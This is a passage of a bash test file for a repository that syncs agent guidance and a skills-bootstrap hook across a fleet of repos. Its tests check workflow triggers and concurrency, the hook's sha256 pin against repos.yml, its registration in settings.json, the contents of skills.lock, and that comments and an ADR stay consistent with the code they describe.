# shellcheck shell=bash
# The self_hosted group's tests, sourced by test/run-tests.sh, which owns the
# fixtures, helpers and globals they use. Split out of run-tests.sh by
# scripts/split-run-tests.py (#757 H9); the group's run order is its
# GROUP_self_hosted array in run-tests.sh.

# ── Test 7a2: sync.yml runs one at a time ────────────────────────────────
#
# Two overlapping runs pushed the same agents-md-sync/update branches and the
# loser went red ("cannot lock ref", "fetch first"). A workflow-level group
# without cancel-in-progress serializes them and never cuts a writing run off.
test_sync_workflow_serialized() {
    echo ""
    echo "=== Test: sync.yml serializes its runs ==="
    local wf="$REPO_ROOT/.github/workflows/sync.yml" group cancel
    group=$(yaml_field "$wf" "concurrency.group" 2>/dev/null) || group=""
    cancel=$(yaml_field "$wf" "concurrency.cancel-in-progress" 2>/dev/null) || cancel=""
    if [[ "$group" == "sync-agents-md" ]]; then
        pass "sync serialized: workflow concurrency group is sync-agents-md"
    else
        fail "sync serialized: workflow concurrency group is '${group}', want sync-agents-md"
    fi
    if [[ "$cancel" == "false" ]]; then
        pass "sync serialized: cancel-in-progress is false"
    else
        fail "sync serialized: cancel-in-progress is '${cancel}', want false (never cut off a run mid-push)"
    fi
}

# ── Test 7a: sync.yml fires on every file that decides what a run does ────
#
# THE BUG THIS PINS. sync.sh reads its policy out of this checkout while it
# runs, and most of that policy is in repos.yml — the exclusion list, the
# skills-bootstrap allowlist, the hook's pinned ref and its sha256. For as
# long as `paths:` did not name repos.yml, a pure repos.yml commit produced
# ZERO sync runs: the fleet's declared state changed, nothing applied it, and
# the diff read as shipped. That made ADR 0001's "fanning a hook security fix
# across the fleet is a reviewable one-line pin bump" false as written.
#
# The expected set is DERIVED from sync.sh, never typed out here. A hand-kept
# list reproduces the same bug one level up: it passes while naming a SUBSET,
# so the entries a future editor is likeliest to prune as noise — the per-repo
# helpers — would be exactly the ones nothing asserts. Deriving means adding a
# helper to sync.sh makes this test demand its `paths:` entry, with no second
# edit to remember.
test_sync_workflow_trigger() {
    echo ""
    echo "=== Test: sync.yml triggers on the files that decide a run ==="

    local paths_file="$TEST_DIR/sync-yml-paths.txt"
    local err_file="$TEST_DIR/sync-yml-paths.err"
    if ! yaml_field "$REPO_ROOT/.github/workflows/sync.yml" "on.push.paths" \
            > "$paths_file" 2> "$err_file"; then
        fail "sync trigger: could not read on.push.paths — $(head -1 "$err_file")"
        return
    fi

    # Every file sync.sh resolves out of this checkout at runtime, read off
    # sync.sh itself: `$SCRIPT_DIR/<helper>` and `$REPO_ROOT/<file>`. The
    # leading-alphanumeric character class is what keeps `$SCRIPT_DIR/..` — the
    # REPO_ROOT computation — from being derived as a watched path. `|| true`
    # on each: no match is grep's exit 1, and under `set -euo pipefail` an
    # empty derivation would abort the suite instead of failing the floor
    # check below, which is the thing that can actually explain it.
    local helpers_file="$TEST_DIR/sync-yml-helpers.txt"
    local roots_file="$TEST_DIR/sync-yml-roots.txt"
    grep -oE '\$SCRIPT_DIR/[A-Za-z0-9][A-Za-z0-9._/-]*' "$REPO_ROOT/scripts/sync.sh" \
        | sed 's#\$SCRIPT_DIR/#scripts/#' > "$helpers_file" || true
    # `[A-Za-z0-9.]` to open, and `/` inside the class: sync.sh resolves
    # `$REPO_ROOT/.claude/hooks/fleet-memory.sh` and
    # `$REPO_ROOT/agents-md/base.md`, and the older pattern could see neither —
    # it stopped at the first slash and refused a leading dot outright, so a
    # reference into a subdirectory derived as a truncated stem or as nothing
    # at all. A path this cannot see is a file whose edit fires no sync, which
    # is the exact failure the test exists to catch.
    grep -oE '\$REPO_ROOT/[A-Za-z0-9.][A-Za-z0-9._/-]*' "$REPO_ROOT/scripts/sync.sh" \
        | sed 's#\$REPO_ROOT/##' > "$roots_file" || true

    # A derivation that quietly matched nothing would satisfy every assertion
    # below and prove nothing at all, so each half has to have found SOMETHING
    # before its result is trusted. Checked as a shape rather than a count: how
    # many helpers sync.sh has is allowed to change, and a count here would
    # then fail in the one place whose message cannot explain it.
    local half
    for half in "$helpers_file" "$roots_file"; do
        if [[ ! -s "$half" ]]; then
            fail "sync trigger: derived no paths from scripts/sync.sh ($(basename "$half")) — it no longer resolves files through \$SCRIPT_DIR/\$REPO_ROOT, so the derivation broke, not the filter"
            return
        fi
    done

    # The three no derivation can see, each for its own reason: the entrypoint
    # never references itself; `agents-md/**` is read one level down, by
    # build-agents-md.sh; and the workflow carries `SYNC_OWNERS`, so it decides
    # WHICH ~20 repos a run touches while — without its own entry — firing no
    # run to apply that decision.
    local want_file="$TEST_DIR/sync-yml-want.txt"
    cat "$helpers_file" "$roots_file" > "$want_file"
    printf '%s\n' "scripts/sync.sh" "agents-md/**" ".github/workflows/sync.yml" \
        >> "$want_file"
    sort -u -o "$want_file" "$want_file"

    # Exact-line matching, not substring: "repos.yml" is a substring of a
    # dozen plausible paths, and a filter naming one of those would satisfy a
    # looser check while watching the wrong file.
    local want
    while IFS= read -r want; do
        [[ -n "$want" ]] || continue
        # An exact entry, or a `<dir>/**` entry that covers it. Exactness
        # still matters within a segment — "repos.yml" is a substring of a
        # dozen plausible paths — so the glob arm walks whole path segments
        # rather than doing a prefix match on the raw string.
        covered=false
        if grep -qxF -- "$want" "$paths_file"; then
            covered=true
        else
            prefix="$want"
            while [[ "$prefix" == */* ]]; do
                prefix="${prefix%/*}"
                if grep -qxF -- "$prefix/**" "$paths_file"; then covered=true; break; fi
            done
        fi
        if $covered; then
            pass "sync trigger: on.push.paths covers $want"
        else
            fail "sync trigger: on.push.paths does not cover $want — editing it would change what the sync does to the fleet with no run to apply the change"
        fi
    done < "$want_file"
}

# Markdown policy and offline provisioning regression checks.
test_on_hold_label() {
    echo ""
    echo "=== Test: on-hold policy and owner-only provisioning ==="
    local out="$TEST_DIR/on-hold-label-tap.txt" rc=0
    node --test --test-reporter=tap "$REPO_ROOT/test/test-on-hold-label.js" > "$out" 2>&1 || rc=$?
    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    if [[ "$rc" -eq 0 && "$pass_n" == "9" && "$fail_n" == "0" ]]; then
        pass "on-hold policy and provisioning: 9 passed"
    else
        fail "on-hold policy and provisioning: exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, pass=9, fail=0): $(tail -20 "$out" | tr '\n' ' ')"
    fi
}

# Prompt-audit sweep policy (ADR 0017): the sweep spec, the changelog
# routine's step 4a that files the trigger, the fire workflow, and the ADR
# index. Never piped: the count and exit code are read from a file.
test_prompt_audit_sweep() {
    echo ""
    echo "=== Test: prompt-audit sweep policy and fire call ==="
    local out="$TEST_DIR/prompt-audit-sweep-tap.txt" rc=0
    node --test --test-reporter=tap "$REPO_ROOT/test/test-prompt-audit-sweep.js" > "$out" 2>&1 || rc=$?
    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    if [[ "$rc" -eq 0 && "$pass_n" == "41" && "$fail_n" == "0" ]]; then
        pass "prompt-audit sweep policy: 41 passed"
    else
        fail "prompt-audit sweep policy: exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, pass=41, fail=0): $(tail -20 "$out" | tr '\n' ' ')"
    fi
}

# The fleet worker fire workflow (fleet-worker-fire.yml): a matrix of the fleet and loop workers, each (or
# thinned by FLEET_WORKER_EVERY_HOURS), the bearer on stdin only, an
# unconfigured URL or bearer fails, and a scheduled loop fire waits on the
# skills-evals pace hold. Never piped.
test_fleet_worker_fire() {
    echo ""
    echo "=== Test: fleet worker fire workflow ==="
    local out="$TEST_DIR/fleet-worker-fire-tap.txt" rc=0
    node --test --test-reporter=tap "$REPO_ROOT/test/test-fleet-worker-fire.js" > "$out" 2>&1 || rc=$?
    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    if [[ "$rc" -eq 0 && "$pass_n" == "38" && "$fail_n" == "0" ]]; then
        pass "fleet worker fire workflow: 38 passed"
    else
        fail "fleet worker fire workflow: exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, pass=38, fail=0): $(tail -20 "$out" | tr '\n' ' ')"
    fi
}

# ── This repo carries no owner payload mirror (ADR 0043) ──────────────────
#
# This repo used to keep a byte copy of agents-md/base.md at
# .claude/hooks/fleet-guidance.md, loaded by its own fleet-memory and Stop
# registrations. ADR 0043 retired it: the owner's plugin covers this repo's
# sessions like any other, so the test now guards the retirement.
test_self_hosted_fleet_payload() {
    echo ""
    echo "=== Test: this repo carries no owner payload mirror (ADR 0043) ==="

    # ADR 0043: no repo, this one included, carries a copy of base.md at
    # .claude/hooks/fleet-guidance.md; the owner's own setup installs it. This
    # repo keeps base.md and the two hook scripts (their tests run them), but
    # not the mirror, nor the fleet-memory and Stop registrations that fed it.
    if [[ -e "$REPO_ROOT/.claude/hooks/fleet-guidance.md" ]]; then
        fail "self-hosted payload: .claude/hooks/fleet-guidance.md must not exist (ADR 0043 retired the mirror)"
    else
        pass "self-hosted payload: no .claude/hooks/fleet-guidance.md mirror"
    fi
    local keep
    for keep in agents-md/base.md .claude/hooks/fleet-memory.sh .claude/hooks/guidance-load-record.sh; do
        if [[ -s "$REPO_ROOT/$keep" ]]; then
            pass "self-hosted payload: $keep is kept (the tests run it)"
        else
            fail "self-hosted payload: $keep is missing"
        fi
    done

    # The source must stay the full guidance, never the stub.
    if grep -qF "Fleet guidance is delivered once per session" "$REPO_ROOT/agents-md/base.md"; then
        fail "self-hosted payload: agents-md/base.md looks like the stub, not the full guidance"
    else
        pass "self-hosted payload: agents-md/base.md is the full guidance, not the stub"
    fi

    local reg
    reg=$(BOOTSTRAP_HOOK_BASENAME="fleet-memory.sh" \
          "$REPO_ROOT/scripts/bootstrap-status.sh" "$REPO_ROOT/.claude/settings.json")
    if [[ "$reg" == "no-entry" ]]; then
        pass "self-hosted payload: fleet-memory.sh is not registered in this repo's settings.json"
    else
        fail "self-hosted payload: fleet-memory.sh is $reg in this repo's settings.json — expected no-entry"
    fi
    reg=$(BOOTSTRAP_HOOK_EVENT="Stop" BOOTSTRAP_HOOK_BASENAME="guidance-load-record.sh" \
          "$REPO_ROOT/scripts/bootstrap-status.sh" "$REPO_ROOT/.claude/settings.json")
    if [[ "$reg" == "no-entry" ]]; then
        pass "self-hosted payload: guidance-load-record.sh is not registered on Stop in this repo's settings.json"
    else
        fail "self-hosted payload: guidance-load-record.sh is $reg on Stop in this repo's settings.json — expected no-entry"
    fi
}

# ── Test 7b: the self-hosted hook matches the pin in repos.yml ────────────
#
# This repo cannot RECEIVE the hook (see the group header), so the two
# mechanisms that keep a consumer's copy honest — sync.sh overwriting a
# drifted hook, drift-report.sh printing `drifted` — are both blind here. This
# assertion and test 7d's are the whole of the guard, on a file that fetches
# and executes instruction text at session start with no approval prompt: this
# one covers the BYTES, 7d covers whether they ever run and whether they have
# a lock to act on. It compares bytes on disk against the digest in repos.yml
# and fetches nothing, so it is as offline and deterministic as the rest of
# the suite.
test_self_hosted_hook_pin() {
    echo ""
    echo "=== Test: the self-hosted skills-bootstrap hook matches the pin ==="

    local hook="$REPO_ROOT/.claude/hooks/skills-bootstrap.sh"
    local pinned registry ref hook_path actual
    if ! pinned=$(yaml_field "$REPO_ROOT/repos.yml" "skills_bootstrap.sha256" 2>&1); then
        fail "self-hosted hook: $pinned"
        return
    fi
    registry=$(yaml_field "$REPO_ROOT/repos.yml" "skills_bootstrap.registry" 2>/dev/null || echo "the registry")
    ref=$(yaml_field "$REPO_ROOT/repos.yml" "skills_bootstrap.ref" 2>/dev/null || echo "<ref>")
    hook_path=$(yaml_field "$REPO_ROOT/repos.yml" "skills_bootstrap.path" 2>/dev/null || echo "<path>")

    # Both remedies named, because which one is right depends on intent and the
    # suite cannot know it: a stale copy is re-fetched, deliberately newer bytes
    # mean the pin moves (and moves for the whole fleet with it).
    local remedy="re-copy it (\`git -C <clone of $registry> show $ref:$hook_path\`), or bump skills_bootstrap.ref + sha256 in repos.yml if the newer bytes are the intended ones"

    if [[ ! -f "$hook" ]]; then
        fail "self-hosted hook: $hook is missing — $remedy"
        return
    fi

    actual=$(sha256sum "$hook" | cut -d' ' -f1)
    if [[ "$actual" == "$pinned" ]]; then
        pass "self-hosted hook: sha256 equals repos.yml's skills_bootstrap.sha256"
    else
        fail "self-hosted hook: $hook hashes to ${actual:0:12}… but repos.yml pins ${pinned:0:12}… — $remedy"
    fi
}

# ── Test 7c: nothing unreachable is bootstrap-allowlisted ────────────────
#
# Both sync.sh and drift-report.sh drop repos BEFORE the per-repo loop that
# consults the allowlist, and neither ever says an allowlist entry was
# ignored. So a name dropped by one of those filters is not an overridden
# decision, it is an invisible one: the entry looks like delivery was chosen
# and nothing will ever act on it. Two filters drop names, and the allowlist
# has to stay clear of BOTH:
#
#   * `exclude:` — checked repo by repo; a run prints "excluded by repos.yml"
#     for the repo and nothing about the allowlist.
#   * `$SELF_REPO` — dropped with the same pre-loop `grep -v "/${SELF_REPO}$"`
#     in both scripts (ADR 0004 fact 5). THIS repo can therefore never be
#     delivered to and never appears in the drift report's bootstrap table; an
#     entry for it would only tell the next reader that the sync maintains
#     this repo's hook, which is the belief that lets a stale copy sit. It
#     self-hosts instead, guarded by 7b and 7d.
#
# Kept honest here because the scripts cannot — check-cron-coverage.js refuses
# a fleet/out_of_scope overlap outright, and these are the same contradiction
# under keys that have no such refusal.
test_bootstrap_allowlist_disjoint() {
    echo ""
    echo "=== Test: exclude: and skills_bootstrap.repos do not overlap ==="

    local excluded_file="$TEST_DIR/repos-excluded.txt"
    local allowed_file="$TEST_DIR/repos-allowlisted.txt"
    local err_file="$TEST_DIR/repos-keys.err"
    if ! yaml_field "$REPO_ROOT/repos.yml" "exclude" > "$excluded_file" 2> "$err_file" \
       || ! yaml_field "$REPO_ROOT/repos.yml" "skills_bootstrap.repos" --nonempty-array > "$allowed_file" 2>> "$err_file"; then
        fail "allowlist overlap: could not read repos.yml — $(head -1 "$err_file")"
        return
    fi

    # Intersected with grep inside an `if`, never as a bare command: no match
    # is grep's exit 1, and under `set -euo pipefail` the empty — i.e. PASSING
    # — case would abort the whole suite before it could report anything.
    local overlap="" repo
    while IFS= read -r repo; do
        [[ -n "$repo" ]] || continue
        if grep -qxF -- "$repo" "$excluded_file"; then
            overlap="${overlap:+$overlap, }$repo"
        fi
    done < "$allowed_file"

    if [[ -z "$overlap" ]]; then
        pass "allowlist overlap: no repo is both excluded and bootstrap-allowlisted"
    else
        fail "allowlist overlap: $overlap is in both exclude: and skills_bootstrap.repos — exclusion is applied first and silently wins, so the allowlist entry can only ever be a no-op that reads as a decision"
    fi

    # Read out of sync.sh rather than written here, so renaming this repo does
    # not leave the assertion guarding a name nothing uses any more.
    local self_repo
    self_repo=$(sed -n 's/^SELF_REPO="\${SYNC_SELF_REPO:-\(.*\)}"$/\1/p' \
        "$REPO_ROOT/scripts/sync.sh")
    if [[ -z "$self_repo" ]]; then
        fail "allowlist overlap: could not read SELF_REPO's default out of scripts/sync.sh — the derivation broke, not the allowlist"
    elif grep -qxF -- "$self_repo" "$allowed_file"; then
        fail "allowlist overlap: $self_repo is this repo, dropped by both scripts before the allowlist is consulted (grep -v \"/\${SELF_REPO}\$\") — the entry cannot deliver anything or be reported on, and it tells the next reader the sync maintains this repo's hook, which it cannot"
    else
        pass "allowlist overlap: this repo ($self_repo) is not bootstrap-allowlisted"
    fi
}

# ── Test 7d: the self-hosted hook is registered, and has a lock to read ───
#
# 7b proves the hook's BYTES are the reviewed ones. It says nothing about
# whether they ever run, or whether they can do anything when they do — and
# the other two thirds of this repo's adoption fail silently, in opposite
# directions:
#
#   * Claude Code runs the hook ONLY if `.claude/settings.json` names it in a
#     SessionStart entry. Drop the registration and the hook sits there,
#     byte-perfect and dead, and no session ever says so — the exact case
#     bootstrap-status.sh exists to classify for consumers.
#   * With no `skills.lock` the hook runs and installs nothing: it prints
#     `skills: DEGRADED — no skills.lock found` into EVERY ephemeral session,
#     forever. repos.yml calls that out as worse than inert, because nothing
#     revisits it.
#
# Neither file is reachable by sync.sh or drift-report.sh here (see the group
# header), so without this both could be deleted with CI fully green. Offline
# and deterministic: the repo's own classifier plus a stdlib JSON read.
test_self_hosted_registration() {
    echo ""
    echo "=== Test: the self-hosted hook is registered and has a lock ==="

    local settings="$REPO_ROOT/.claude/settings.json"
    local lock="$REPO_ROOT/skills.lock"
    local state

    # The same classifier sync.sh and drift-report.sh use on consumers, so
    # "registered" means here exactly what it means in the drift report — a
    # second opinion hand-rolled in this file could disagree with the fleet's.
    if [[ ! -f "$settings" ]]; then
        fail "self-hosted registration: $settings is missing — the hook is delivered but nothing runs it; regenerate with scripts/register-bootstrap-hook.sh"
    else
        state=$("$REPO_ROOT/scripts/bootstrap-status.sh" "$settings")
        if [[ "$state" == "registered" ]]; then
            pass "self-hosted registration: .claude/settings.json registers the hook"
        else
            fail "self-hosted registration: bootstrap-status.sh reads '$state', not 'registered' — the hook would never run; re-run scripts/register-bootstrap-hook.sh"
        fi
    fi

    # Only the keys the hook itself requires before it can install anything:
    # a `registry`/`ref` to fetch from, at least one bundle to fetch, and a
    # `skills` object of digests to verify against. Not a schema check and not
    # a currency check — `generate_skills_lock.py --check`, in the registry,
    # owns whether the digests still match the pinned ref, and it needs the
    # network this suite must not touch.
    if [[ ! -f "$lock" ]]; then
        fail "self-hosted registration: $lock is missing — the hook would print 'skills: DEGRADED — no skills.lock found' into every ephemeral session"
        return
    fi
    local lock_err
    if lock_err=$(python3 -c '
import json, sys

with open(sys.argv[1], encoding="utf-8") as handle:
    try:
        lock = json.load(handle)
    except Exception as exc:
        sys.exit("not valid JSON (%s)" % exc.__class__.__name__)

if not isinstance(lock, dict):
    sys.exit("top level is not an object")
for key in ("registry", "ref"):
    if not isinstance(lock.get(key), str) or not lock[key].strip():
        sys.exit("%s is missing or empty" % key)
if not isinstance(lock.get("bundles"), list) or not lock["bundles"]:
    sys.exit("bundles is missing or empty")
if not isinstance(lock.get("skills"), dict) or not lock["skills"]:
    sys.exit("skills is missing or empty")
' "$lock" 2>&1); then
        pass "self-hosted registration: skills.lock carries the keys the hook reads"
    else
        fail "self-hosted registration: skills.lock is unusable — $lock_err"
    fi
}

# ── Test 7e: the lock-bump workflow says what the script needs ────────────
#
# Read off the REAL file in this checkout, like the four tests above it,
# because nothing syncs or reports on this repo. Three of these are not style:
#
#   * every `uses:` is a 40-hex commit pin (fleet rule — a tag is a movable
#     pointer, and this job holds a token that can push to ~20 repos);
#   * the registry checkout is `fetch-depth: 0`, because --repin proves the
#     checkout IS the registry by finding the commit the lock already pins,
#     and a shallow clone does not contain it;
#   * the job can actually fire, and publishes no status context — which is
#     what puts its `concurrency:` group on the safe side of the rule in
#     AGENTS.md about required checks.
# ── The bump script's own comments, checked against the bump script ───────
#
# This repo's rule is that a comment must not assert anything a reader cannot
# check — and the ones with teeth are the ABSOLUTES, because an absolute stays
# readable long after the code beneath it stops being described by it. Each
# assertion below is a RELATION between two things in the same file, never a
# constant: the presence of the behaviour is asserted first, so a claim that
# nothing does X can only be flagged in a file that visibly does X.
test_bump_script_self_consistency() {
    echo ""
    echo "=== Test: bump-consumer-locks.sh's comments against its own code ==="

    local script="$REPO_ROOT/scripts/bump-consumer-locks.sh"
    if grep -qF -- '--repin-source "$reg@"' "$script"; then
        pass "self-consistency: this script does advance a federated pin, so the claims below have a subject"
    else
        fail "self-consistency: this script does advance a federated pin, so the claims below have a subject"
        return
    fi
    # Both of these stood forty lines above the loop that contradicts them, so
    # a reader going top to bottom met the false absolute first.
    #
    # EACH NEEDLE IS THE WHOLE SENTENCE, through `assert_prose_*`, which
    # flattens the comment's line breaks and its `#` markers before matching.
    # It could not be, once: `grep -F` matches within one line, so the
    # full-sentence form of either of these matched nothing in EITHER version
    # of the file and PASSED while the sentence was still there — measured
    # against the pre-fix script. The truncated fragments that replaced them
    # were live but arbitrary, and each was one rewrap away from the same
    # green light wired to nothing.
    assert_prose_omits "$script" "nothing in this system ever advances a federated pin" \
        "self-consistency: no comment claims a federated pin is never advanced"
    assert_prose_omits "$script" "the moment a federated checkout sits ahead of its pin that FAILED: is permanent" \
        "self-consistency: no comment claims a federated FAILED: can never be cleared"

    # _agent-guidance#65. The cross-repo block asked a future reader to rewrite
    # an agentskills paragraph beginning "One consequence to expect rather than
    # re-discover", which that repo had already replaced — so the instruction
    # pointed at text that is not there, and a stale cross-repo pointer is read
    # and believed exactly like a stale SHA-pin version comment. Two halves,
    # because deleting the whole block would leave the agentskills side (which
    # names this one by its heading) pointing at nothing: the heading stays,
    # the discharged request does not.
    if grep -qF -- 'A SIBLING SITE MOVES WITH THIS' "$script"; then
        pass "self-consistency: the cross-repo block agentskills names by heading still exists"
    else
        fail "self-consistency: the cross-repo block agentskills names by heading still exists"
    fi
    assert_prose_omits "$script" "carries a paragraph beginning \"One consequence to expect rather than re-discover\"" \
        "self-consistency: it no longer asks for an edit to a paragraph that is gone"
    # The request read "It is a one-paragraph edit over there — make it when
    # that / repo is next open" — wrapped after "that", which is why this is a
    # prose assertion and not a `grep -F` for a fragment that happens to fit
    # one line.
    assert_prose_omits "$script" "It is a one-paragraph edit over there — make it when that repo is next open" \
        "self-consistency: and carries no outstanding cross-repo request at all"

    # ── EVERY PER-REPO SENTENCE ABOUT THE SCOPED SHORTFALL NAMES THE PAIR,
    #    which is what makes the library's claim to hold the whole set of them
    #    checkable rather than a comment a reader has to trust.
    #
    #    THE SPLIT IS THE POINT. Above the per-repo loop there are exactly two
    #    sentences that may name ONE scoped flag: the `--only` probe's warning
    #    and the `--repin-source` probe's. Each is emitted by the probe that
    #    tested that one flag, so each names what it measured. Below the loop
    #    header nothing has measured either flag on its own —
    #    FED_ADVANCE_AVAILABLE is the conjunction and it is all a per-repo
    #    sentence has — so a per-repo sentence naming one conjunct is false on
    #    the generator carrying the other. That was the shipped defect: two
    #    annotations in this half said "this generator cannot say which one" /
    #    "cannot say whether a FEDERATED source has moved with it".
    #
    #    Nothing else covers this half. The cross product governs the PR body
    #    and the self-named log line; these `::warning::`s are neither, and a
    #    sixth sentence added here tomorrow would be guarded by nothing.
    #    SENTENCES ONLY, which is why this reads the lines that PRINT rather
    #    than every line naming a flag. Below the loop header the flags are
    #    also passed to the generator and interpolated into
    #    `repin_source_flags_shown`; neither is a sentence, and the second is
    #    a value the claims library governs.
    local below scoped_offenders
    below=$(awk '/^for repo_name in /{f=1} f' "$script")
    scoped_offenders=$(printf '%s\n' "$below" \
        | grep -nE -- '::warning::|^[[:space:]]*(log|fail) "' \
        | grep -E -- '--check-current --only|--repin-source|scoped question' \
        | grep -vF -- '${SCOPED_FLAG_PAIR}' \
        | grep -vE '^[[:space:]]*[0-9]+:[[:space:]]*#' || true)
    if [[ -z "$scoped_offenders" ]]; then
        pass "self-consistency: every per-repo sentence about the scoped shortfall names the PAIR, not one flag"
    else
        fail "self-consistency: every per-repo sentence about the scoped shortfall names the PAIR, not one flag — $(printf '%s' "$scoped_offenders" | head -3 | tr '\n' ' ')"
    fi
}

# ── ADR 0009's cited measurement, against the report it describes ─────────
#
# The ADR quotes a three-way measurement of `--check-current` as the evidence
# for its decision. Two of the three were taken against the generator as it
# stood BEFORE the paired PR and became checkably false when that PR grouped
# the report by source — a decision that is right, with stated evidence that is
# quotable and wrong, which is worse than vague evidence. The relation asserted
# here is in-repo and real: this suite's own stand-in reproduces the per-source
# report, so an ADR beside it cannot claim a single headline for every case.
test_adr_0009_self_consistency() {
    echo ""
    echo "=== Test: ADR 0009's cited measurement against the report it describes ==="

    local adr="$REPO_ROOT/docs/decisions/0009-a-federated-pin-advances-on-a-scoped-question.md"
    local suite="$REPO_ROOT/test/run-tests.sh"
    if [[ -f "$adr" ]]; then
        pass "ADR 0009: the record exists to check"
    else
        fail "ADR 0009: the record exists to check"
        return
    fi
    if grep -qF 'ONE BLOCK PER DRIFTED SOURCE' "$suite"; then
        pass "ADR 0009: the stand-in really does print one block per drifted source"
    else
        fail "ADR 0009: the stand-in really does print one block per drifted source"
        return
    fi
    assert_prose_omits "$adr" "**all three drifted** — still exactly one headline." \
        "ADR 0009: it does not claim one headline for several drifted sources"
    # The old bullet wrapped after "primary's" ("the same headline, still
    # naming the primary's / clean sha"), and a `grep -F` for the sentence
    # therefore matched nothing in either version and could not go red —
    # measured against the pre-fix ADR, where the full-sentence form passed
    # while the bullet was still there. These are prose assertions for that
    # reason: the whole sentence is the needle, and the ADR may rewrap.
    assert_prose_omits "$adr" "the same headline, still naming the primary's clean sha" \
        "ADR 0009: it does not claim a source-only drift is attributed to the primary"
    assert_prose_omits "$adr" "\`check_current\` returns one flat list of differences across every source" \
        "ADR 0009: it does not describe, in the present tense, a shape the generator no longer has"
    # And the half that DOES still reproduce has to still be there, or the
    # absences above are satisfiable by deleting the evidence outright.
    assert_prose_contains "$adr" "**only the primary edited, the source exactly at its pin**" \
        "ADR 0009: the measurement that actually justifies the decision is still cited"
}

test_bump_workflow() {
    echo ""
    echo "=== Test: skills-lock-bump.yml is pinned, scheduled and scoped ==="

    local wf="$REPO_ROOT/.github/workflows/skills-lock-bump.yml"
    local steps_file="$TEST_DIR/bump-workflow-steps.txt"
    local err_file="$TEST_DIR/bump-workflow.err"

    # N6: scoped to the `bump` job, the way test_ci_workflow_shape's own S2
    # fix scoped its call and S5 scoped workflow_step_by_run. An UNSCOPED
    # call concatenates every job's steps in `jobs:` object-key order, so the
    # two assertions below — "every uses: is pinned" and "the registry
    # checkout is fetch-depth: 0" — would read whichever job the YAML parser
    # visited first. Today that is a distinction without a difference (this
    # file has exactly one job, asserted immediately below so it stays that
    # way knowingly), which is precisely why an unscoped call survives here:
    # nothing makes it wrong until the day someone adds a second job, and on
    # that day the failure is a FALSE GREEN — a decoy `prep` job with its own
    # fetch-depth: 0 registry checkout lets a shallow `bump` checkout pass.
    if ! workflow_steps "$wf" bump > "$steps_file" 2> "$err_file"; then
        fail "bump workflow: could not parse $wf — $(head -1 "$err_file")"
        return
    fi

    # The other half of that guard: if a second job ever appears here, this
    # is what says so, rather than the assertions above quietly changing
    # scope. workflow_shape emits one "job <name>" line per key under `jobs:`.
    local bump_shape="$TEST_DIR/bump-workflow-shape.txt"
    if workflow_shape "$wf" > "$bump_shape" 2>/dev/null; then
        local bump_jobs
        bump_jobs=$(awk '$1 == "job" { print $2 }' "$bump_shape" | tr '\n' ' ')
        if [[ "$bump_jobs" == "bump " ]]; then
            pass "bump workflow: it declares exactly one job, 'bump' — the scope the assertions below read"
        else
            fail "bump workflow: expected exactly one job named 'bump' (the assertions below are scoped to it) — got '${bump_jobs:-none}'"
        fi
    else
        fail "bump workflow: could not read its job set"
    fi
    if [[ -s "$steps_file" ]]; then
        pass "bump workflow: parses, and declares at least one step"
    else
        fail "bump workflow: parses, and declares at least one step — it declares none, so every assertion below would be vacuous"
        return
    fi

    # Lockfile form (ADR 0024): each uses: is an exact vX.Y.Z tag that
    # actions.lock lists for this workflow. A major-only `@v4` would satisfy a
    # looser check while naming a moving target, and a tag the lockfile does
    # not list is not locked at all.
    local locked_file="$TEST_DIR/bump-workflow-locked.txt"
    if ! lock_entries ".github/workflows/skills-lock-bump.yml" > "$locked_file" 2>/dev/null; then
        fail "bump workflow: could not read its entries in .github/workflows/actions.lock"
        return
    fi
    local uses unpinned=""
    while read -r uses _ _; do
        [[ "$uses" == "-" ]] && continue
        if [[ ! "$uses" =~ ^[^@[:space:]]+@v[0-9]+\.[0-9]+\.[0-9]+$ ]] \
           || ! grep -qxF -- "${uses,,}" "$locked_file"; then
            unpinned="${unpinned:+$unpinned, }$uses"
        fi
    done < "$steps_file"
    if [[ -z "$unpinned" ]]; then
        pass "bump workflow: every uses: is an exact tag locked in actions.lock"
    else
        fail "bump workflow: not an exact tag locked in actions.lock — $unpinned"
    fi

    local registry_depth
    registry_depth=$(awk '$2 == "Adam-S-Daniel/adam-agentskills" { print $3 }' "$steps_file")
    if [[ "$registry_depth" == "0" ]]; then
        pass "bump workflow: the registry is checked out at full depth"
    else
        fail "bump workflow: the registry needs fetch-depth: 0 (got '${registry_depth:-none}') — --repin looks for the commit the lock already pins, and a shallow clone does not have it"
    fi

    local field
    # The cron is in .github/scheduler.yml, which the fleet's workflow
    # scheduler dispatches from; a cron left in the workflow would only start
    # a second, late run of each slot.
    if yaml_field "$wf" "on.schedule" >/dev/null 2>&1; then
        fail "bump workflow: on.schedule is set again — its cron belongs in .github/scheduler.yml"
    else
        pass "bump workflow: no on.schedule; the workflow scheduler dispatches it"
    fi
    local got_cron
    if got_cron=$(node -e '
const YAML = require(process.argv[1] + "/node_modules/yaml");
const doc = YAML.parse(require("node:fs").readFileSync(process.argv[1] + "/.github/scheduler.yml", "utf8"));
process.stdout.write(String(doc["skills-lock-bump.yml"].schedules[0].cron));
' "$REPO_ROOT" 2>/dev/null) \
       && [[ "$got_cron" == "41 1,7,13,19 * * *" ]]; then
        pass "bump workflow: .github/scheduler.yml schedules it at 41 1,7,13,19 * * *"
    else
        fail "bump workflow: .github/scheduler.yml should schedule it at '41 1,7,13,19 * * *', got '${got_cron:-nothing}'"
    fi
    for field in "on.repository_dispatch.types.0:skills-lock-bump" \
                 "on.workflow_dispatch.inputs.dry_run.type:boolean" \
                 "permissions.contents:read" \
                 "concurrency.group:skills-lock-bump" \
                 "concurrency.cancel-in-progress:false"; do
        local path="${field%%:*}" want="${field#*:}" got
